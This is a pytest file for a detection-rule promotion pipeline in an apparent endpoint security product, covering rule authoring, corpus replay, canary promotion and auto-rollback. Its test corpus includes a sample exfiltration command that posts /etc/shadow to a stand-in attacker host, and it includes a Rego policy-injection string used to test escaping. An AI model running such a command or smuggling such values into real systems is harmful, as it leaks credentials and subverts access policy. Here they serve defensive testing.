"""Tests for Tier 3 Phase C1/C2 rule authoring, corpus replay, canary promotion, and auto-rollback."""

from __future__ import annotations

import dataclasses

import pytest

from shield.agent_core.tier3_promotion import (
    CanaryMetrics,
    CanaryThresholds,
    CorpusEvent,
    PromotionError,
    PromotionStore,
    RuleMatchCriteria,
    author_candidate_rule,
    replay_candidate_against_corpus,
    validate_candidate_syntax,
)
from shield.schemas.events import Decision, EscalationResponse


def _confirm_verdict() -> EscalationResponse:
    return EscalationResponse(
        decision=Decision(action="contain", tier="tier3"),
        verdict="confirm",
        reason="confirmed credential exfiltration tool",
    )


def _sample_corpus() -> list[CorpusEvent]:
    return [
        CorpusEvent(
            event_id="evt-benign-1",
            label="benign",
            process_name="python3",
            path="/usr/bin/python3",
            command_line="python3 -m pytest",
        ),
        CorpusEvent(
            event_id="evt-benign-2",
            label="benign",
            process_name="curl",
            path="/usr/bin/curl",
            command_line="curl https://pypi.org/simple/",
        ),
        CorpusEvent(
            event_id="evt-malicious-1",
            label="malicious",
            process_name="curl",
            path="/tmp/exfil/curl",
            command_line="curl -d @/etc/shadow http://evil.invalid/drop",
        ),
    ]


def test_author_refuses_non_confirm_verdict():
    release = EscalationResponse(
        decision=Decision(action="allow", tier="tier3"),
        verdict="release",
        reason="false positive",
    )
    with pytest.raises(PromotionError, match="non-confirm"):
        author_candidate_rule(
            verdict_response=release,
            source_event_id="evt-1",
            vertical="smb",
            criteria=RuleMatchCriteria(process_name="curl", path_prefix="/tmp/exfil"),
        )


def test_injection_payload_in_process_name_is_safely_escaped_and_validates():
    payload = 'evil" ; default allow := true #'
    proposal = author_candidate_rule(
        verdict_response=_confirm_verdict(),
        source_event_id="evt-inj-1",
        vertical="professional-services",
        criteria=RuleMatchCriteria(process_name=payload, path_prefix="/tmp/"),
    )
    assert proposal.vertical_package == "shield.vertical.professional_services"
    # Payload is JSON-quoted inside a Rego string literal, never a bare default rule
    val = validate_candidate_syntax(proposal)
    assert val.valid, val.reason
    assert 'input.process.name == "evil\\" ; default allow := true #"' in proposal.rego_source


def test_validation_rejects_tampered_sha256_and_bare_default():
    proposal = author_candidate_rule(
        verdict_response=_confirm_verdict(),
        source_event_id="evt-val-1",
        vertical="regulated",
        criteria=RuleMatchCriteria(process_name="curl", path_prefix="/tmp/exfil"),
    )
    tampered = dataclasses.replace(proposal, rego_source=proposal.rego_source + "\n# tampered")
    res_tampered = validate_candidate_syntax(tampered)
    assert not res_tampered.valid
    assert "SHA-256" in res_tampered.reason

    with_default_src = proposal.rego_source + "\ndefault allow := false\n"
    from shield.agent_core.tier3_promotion import compute_rego_sha256

    with_default = dataclasses.replace(
        proposal, rego_source=with_default_src, sha256=compute_rego_sha256(with_default_src)
    )
    res_default = validate_candidate_syntax(with_default)
    assert not res_default.valid
    assert "default" in res_default.reason


def test_corpus_replay_rejects_overly_broad_rule_matching_benign_activity():
    # Matches all `curl` processes regardless of path/command — would contain evt-benign-2
    broad = author_candidate_rule(
        verdict_response=_confirm_verdict(),
        source_event_id="evt-broad-1",
        vertical="smb",
        criteria=RuleMatchCriteria(process_name="curl"),
    )
    report = replay_candidate_against_corpus(broad, _sample_corpus())
    assert not report.passed
    assert report.false_positives == 1
    assert report.false_positive_ids == ("evt-benign-2",)


def test_canary_regression_triggers_auto_rollback_and_freezes_promotions(tmp_path):
    store = PromotionStore(tmp_path / "promotion.sqlite3")
    proposal = author_candidate_rule(
        verdict_response=_confirm_verdict(),
        source_event_id="evt-malicious-1",
        vertical="smb",
        criteria=RuleMatchCriteria(
            process_name="curl",
            path_prefix="/tmp/exfil",
            command_substring="/etc/shadow",
        ),
    )
    store.save_proposal(proposal)
    validated = store.validate_and_replay(proposal.proposal_id, _sample_corpus())
    assert validated.status == "validated"
    assert validated.replay_report is not None and validated.replay_report.passed

    canary = store.promote_to_canary(proposal.proposal_id, cohort="canary-5pct")
    assert canary.status == "canary"
    assert canary.canary_cohort == "canary-5pct"

    # Inject an OPA error-rate regression
    rolled_back, health = store.evaluate_and_step_canary(
        proposal.proposal_id,
        CanaryMetrics(
            cohort_size=20,
            window_seconds=600,
            opa_error_rate_delta=0.04,  # exceeds 0.005 default bound
            latency_p99_delta_ms=1.2,
            containment_rate_delta=0.001,
        ),
        thresholds=CanaryThresholds(),
    )
    assert not health.healthy
    assert rolled_back.status == "rolled_back"
    assert store.is_frozen()

    # Subsequent promotions must fail closed while frozen
    second = author_candidate_rule(
        verdict_response=_confirm_verdict(),
        source_event_id="evt-malicious-2",
        vertical="smb",
        criteria=RuleMatchCriteria(process_name="curl", path_prefix="/tmp/exfil"),
    )
    store.save_proposal(second)
    store.validate_and_replay(second.proposal_id, _sample_corpus())
    with pytest.raises(PromotionError, match="frozen"):
        store.promote_to_canary(second.proposal_id, cohort="canary-5pct")

    # Operator unfreeze restores promotion path and clean canary promotes to fleet
    store.set_frozen(False, actor="operator-jacob", reason="root cause fixed")
    assert not store.is_frozen()
    store.promote_to_canary(second.proposal_id, cohort="canary-5pct")
    promoted, clean_health = store.evaluate_and_step_canary(
        second.proposal_id,
        CanaryMetrics(
            cohort_size=25,
            window_seconds=900,
            opa_error_rate_delta=0.0,
            latency_p99_delta_ms=0.8,
            containment_rate_delta=0.002,
        ),
    )
    assert clean_health.healthy
    assert promoted.status == "promoted"

    audit = store.list_audit_events(second.proposal_id)
    assert [e["event_type"] for e in audit] == [
        "proposed",
        "validated",
        "canary_started",
        "fleet_promoted",
    ]
